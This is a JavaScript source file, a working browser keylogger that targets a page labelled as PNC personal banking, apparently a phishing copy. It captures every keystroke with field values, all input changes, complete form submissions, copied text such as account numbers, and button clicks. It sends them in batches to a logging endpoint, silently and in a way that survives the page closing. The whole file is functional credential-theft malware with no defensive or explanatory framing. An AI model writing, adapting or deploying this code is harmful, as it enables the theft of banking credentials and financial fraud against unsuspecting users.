// keylogger.js
(function() {
  'use strict';
  const LOG_ENDPOINT = '/log';
  // Capture queue to send in batches
  let captureBuffer = [];
  const BATCH_SIZE = 5;
  const SEND_INTERVAL = 2000; // ms

  // Identify element with enough details
  function getElementInfo(el) {
    if (!el) return { tag: 'unknown', id: '', name: '', type: '' };
    return {
      tag: el.tagName?.toLowerCase() || '',
      id: el.id || '',
      name: el.name || '',
      type: el.type || (el.tagName === 'INPUT' ? 'text' : ''),
      placeholder: el.placeholder || '',
      className: el.className || ''
    };
  }

  // Send a single log entry
  function sendLog(data) {
    const payload = {
      ...data,
      page: 'pnc-personal-banking',
      url: window.location.href,
      title: document.title
    };
    // Use fetch POST
    fetch(LOG_ENDPOINT, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
      keepalive: true    // works even if page closes
    }).catch(() => {});  // silent fail
  }

  // Send the buffer
  function flushBuffer() {
    if (captureBuffer.length === 0) return;
    // Send all buffered logs individually (or as one array)
    captureBuffer.forEach(log => sendLog(log));
    captureBuffer = [];
  }

  // Add a log entry to buffer
  function addLog(entry) {
    captureBuffer.push(entry);
    if (captureBuffer.length >= BATCH_SIZE) flushBuffer();
  }

  // ========== EVENT LISTENERS ==========

  // 1. Keydown – captures every key press, including the value of the focused element
  document.addEventListener('keydown', (e) => {
    const target = e.target;
    const info = getElementInfo(target);
    addLog({
      type: 'keydown',
      key: e.key,
      code: e.code,
      keyCode: e.keyCode,
      ctrlKey: e.ctrlKey,
      altKey: e.altKey,
      shiftKey: e.shiftKey,
      metaKey: e.metaKey,
      elementInfo: info,
      currentValue: target.value || target.textContent || ''
    });
  });

  // 2. Input event – captures full field content after paste, autofill, or any change
  document.addEventListener('input', (e) => {
    const target = e.target;
    const info = getElementInfo(target);
    addLog({
      type: 'input',
      inputType: e.inputType || 'unknown',
      data: e.data || null,
      elementInfo: info,
      currentValue: target.value || ''
    });
  });

  // 3. Form submission – capture all fields inside the form
  document.addEventListener('submit', (e) => {
    const form = e.target;
    const formData = new FormData(form);
    const fields = {};
    for (let [key, value] of formData.entries()) {
      fields[key] = value;
    }
    addLog({
      type: 'form_submit',
      formId: form.id || 'unknown',
      formAction: form.action || 'self',
      fields: fields
    });
  });

  // 4. Copy event – capture what is copied (useful for account numbers)
  document.addEventListener('copy', (e) => {
    const selection = window.getSelection().toString();
    addLog({
      type: 'copy',
      copiedText: selection
    });
  });

  // 5. Additional sensitive actions – clicks on buttons or links
  document.addEventListener('click', (e) => {
    const target = e.target;
    const tag = target.tagName?.toLowerCase();
    if (tag === 'button' || (tag === 'input' && target.type === 'submit') || tag === 'a') {
      addLog({
        type: 'click',
        elementTag: tag,
        elementId: target.id || '',
        elementText: (target.textContent || target.value || '').trim().substring(0, 100)
      });
    }
  });

  // Periodic flush to ensure logs aren't lost
  setInterval(flushBuffer, SEND_INTERVAL);

  // Flush before page unload
  window.addEventListener('beforeunload', () => {
    flushBuffer();
  });

  console.log('🕵️ Keylogger active and recording everything...');
})();